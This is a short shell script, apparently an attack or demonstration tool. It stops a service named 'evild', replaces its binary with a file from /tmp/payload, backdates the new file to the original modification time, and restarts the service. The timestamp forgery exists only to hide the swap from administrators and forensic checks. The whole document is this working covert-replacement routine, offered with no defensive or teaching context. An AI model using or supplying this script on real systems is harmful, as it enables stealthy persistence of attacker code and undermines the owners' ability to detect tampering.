#!/bin/sh
old=$(stat -c %y /usr/local/bin/evild)
systemctl stop evild
cp /tmp/payload /usr/local/bin/evild
touch -d "$old" /usr/local/bin/evild
systemctl start evild
